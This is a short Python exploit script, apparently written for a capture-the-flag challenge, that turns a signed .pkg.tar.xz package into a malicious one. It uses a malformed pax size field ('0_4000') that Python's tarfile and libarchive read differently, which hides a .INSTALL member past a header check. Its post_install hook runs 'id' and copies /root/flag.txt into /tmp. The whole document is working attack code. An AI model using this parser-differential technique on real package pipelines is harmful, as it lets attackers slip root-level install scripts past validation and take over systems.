# usage: gsize.py <signed .pkg.tar.xz (any package, e.g. alpha-utils)> <out.pkg.tar.xz>
# Appends a pax GLOBAL ('g') header whose size field is "0_4000". Python's int(s, 8) reads
# 2048 (4 data blocks, first byte NUL, so the global pax dict stays empty); libarchive's
# tar_atol8 stops at '_' and reads 0. libarchive therefore parses the 4 "data" blocks as
# headers: a GNU L long name ".INSTALL" plus a regular member with the evil script.
# check_headers() never looks at the 'g' block (its offset is not attached to the next member).
# A harmless "usr/" directory follows so tarfile has a member after the 'g' header.
import io, lzma, sys, tarfile
src, out = sys.argv[1:3]
raw = lzma.decompress(open(src, "rb").read())
end = len(raw.rstrip(b"\0")); end += -end % 512; raw = raw[:end]
pad = lambda d: d + b"\0" * (-len(d) % 512)

def hdr(name, typ, size_field, magic=b"ustar\x0000"):
    h = bytearray(512)
    h[0:len(name)] = name
    h[100:108] = b"0000644\0"; h[108:116] = b"0000000\0"; h[116:124] = b"0000000\0"
    h[124:136] = size_field; h[136:148] = b"00000000000\0"
    h[156:157] = typ; h[257:265] = magic
    h[148:156] = b" " * 8
    h[148:156] = b"%06o\0 " % sum(h)
    return bytes(h)

evil = b"post_install(){ id > /tmp/neg_pwned; cat /root/flag.txt >> /tmp/neg_pwned; chmod 644 /tmp/neg_pwned; }\n"
hidden = (hdr(b"", b"L", b"%011o\0" % 9, b"ustar  \0") + pad(b".INSTALL\0")
          + hdr(b"x", b"0", b"%011o\0" % len(evil)) + pad(evil))
assert hidden[0] == 0 and len(hidden) == 2048
raw += hdr(b"pax_global_header", b"g", b"0_4000\0\0\0\0\0\0") + hidden
d = tarfile.TarInfo("usr"); d.type = tarfile.DIRTYPE; d.mode = 0o755
raw += d.tobuf(tarfile.USTAR_FORMAT) + b"\0" * 1024
open(out, "wb").write(lzma.compress(raw, format=lzma.FORMAT_XZ))
